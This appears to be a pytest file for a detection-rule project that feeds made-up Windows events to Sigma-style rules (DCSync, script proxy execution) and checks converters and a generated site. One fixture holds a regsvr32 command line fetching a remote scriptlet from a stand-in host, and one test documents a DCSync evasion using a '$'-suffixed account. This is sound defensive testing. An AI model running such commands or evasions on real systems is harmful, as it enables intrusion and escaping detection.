"""Small made-up events that check the machinery, not the rules."""

import importlib.util
import json
import re
import sys
import types
import zipfile

import pytest

from ruleproof import data, engine, queries, site
from ruleproof.events import flatten, read_otrf
from ruleproof.rules import load_rules

RULES = {r.slug: r for r in load_rules()}
BASE = {"Computer": "PC", "RecordID": 1, "Time": "2026-01-01T00:00:00Z"}
SYSMON = "Microsoft-Windows-Sysmon/Operational"


def alerts(slug, **event):
    return len(engine.run([BASE | event], [RULES[slug]])[slug])


def dcsync(user):
    return alerts(
        "dcsync",
        Channel="Security",
        EventID=4662,
        AccessMask="0x100",
        SubjectUserName=user,
        Properties="%%7688 {1131F6AD-9C07-11D1-F79F-00C04FC2DCD2}",
    )


def test_dcsync_ignores_domain_controllers():
    assert dcsync("Administrator") == 1  # also shows that matching ignores upper and lower case
    assert dcsync("DC1$") == 0


def test_a_missing_field_does_not_hide_an_event():
    event = {
        "Channel": SYSMON,
        "EventID": 1,
        "CommandLine": "x.exe /s /u /i:http://a.example/b.sct scrobj.dll",
    }
    assert alerts("script-proxy-execution", **event) == 1


def test_known_blind_spot_of_the_dcsync_rule():
    assert dcsync("STOLEN-PC$") == 0  # documented under `evade`; this test makes sure it stays documented
    assert any("$" in line for line in RULES["dcsync"].case["evade"])


def test_flatten_keeps_the_real_channel_of_event_104():
    system = {"Channel": "System", "EventID": {"#text": 104}, "Computer": "PC", "EventRecordID": 7}
    flat = flatten(
        {
            "System": system,
            "UserData": {"LogFileCleared": {"Channel": "Application", "SubjectUserName": "bob"}},
        }
    )
    assert (flat["Channel"], flat["UserData_Channel"], flat["EventID"]) == ("System", "Application", 104)


def test_otrf_reader_handles_missing_ids_and_mac_files(tmp_path):
    path = tmp_path / "a.zip"
    with zipfile.ZipFile(path, "w") as archive:
        archive.writestr("__MACOSX/._a.json", b"\x00\x05")
        archive.writestr("a.json", json.dumps({"EventID": 1, "Channel": "X", "Hostname": "H", "TimeCreated": "T"}))
    assert list(read_otrf(path)) == [
        {
            "EventID": 1,
            "Channel": "X",
            "Hostname": "H",
            "TimeCreated": "T",
            "Computer": "H",
            "RecordID": 1,
            "Time": "T",
        }
    ]


def test_saved_queries_match_the_rules():
    for name, content in queries.convert().items():
        assert (queries.QUERIES / name).read_text() == content, f"{name} is out of date: run `ruleproof convert`"


@pytest.fixture
def kql(monkeypatch):
    """Load the KQL tool without the Microsoft backend, which lives in its own environment."""
    for name in ("sigma.backends.kusto", "sigma.pipelines.azuremonitor", "sigma.pipelines.microsoftxdr"):
        fake = types.ModuleType(name)
        fake.KustoBackend = fake.azure_monitor_pipeline = fake.microsoft_xdr_pipeline = None
        monkeypatch.setitem(sys.modules, name, fake)
    spec = importlib.util.spec_from_file_location("convert_kql", data.ROOT / "tools" / "convert_kql.py")
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


def test_dead_kql_is_recognised(kql):
    assert kql.DEAD_WILDCARD.search('RegistryKey =~ "HKEY_USERS*"')
    assert not kql.DEAD_WILDCARD.search('ProcessCommandLine contains "comsvcs"')
    for path in (data.ROOT / "queries" / "kql").glob("*.kql"):
        assert not kql.DEAD_WILDCARD.search(path.read_text()), path.name


def test_site_builds_and_every_link_works(tmp_path):
    assert site.build(tmp_path) == 17
    for page in tmp_path.rglob("*.html"):
        for link in re.findall(r'(?:href|src)="([^"#]+)', page.read_text()):
            if not link.startswith("http"):
                assert (page.parent / link).resolve().exists(), f"{page.name} links to {link}"


def test_readme_matches_the_results():
    text = (data.ROOT / "README.md").read_text()
    assert site.with_table(text) == text, "run `ruleproof convert`"
    ctx = site.context()
    lsass = ctx["by"]["lsass-memory-access"]
    top = [count for _, count in lsass["sources"][:2]]
    facts = [
        f"{ctx['draft_tuned']:,} alerts to {ctx['tuned']} on three",
        f"caught {ctx['caught']} of {len(ctx['exam'])} attacks",
        f"it raised {lsass['unseen']:,}",
        f"Process Explorer caused {top[0]:,} LSASS alerts, an Avast installer {top[1]:,}",
        f"{ctx['by']['uac-bypass-registry-hijack']['draft']:,} false alerts",
        f"{ctx['recordings']} recordings",
        f"from {lsass['alerts']:,} alerts to {ctx['second'][0]['alerts']} on the same seven",
    ]
    assert [f for f in facts if f not in text] == []
    for link in re.findall(r"\]\(([^)#]+)\)", text):
        assert link.startswith("http") or (data.ROOT / link).exists(), link


def test_log_values_are_escaped():
    assert str(site.highlight("<script>cmd</script>", ["cmd"])) == "&lt;script&gt;<mark>cmd</mark>&lt;/script&gt;"
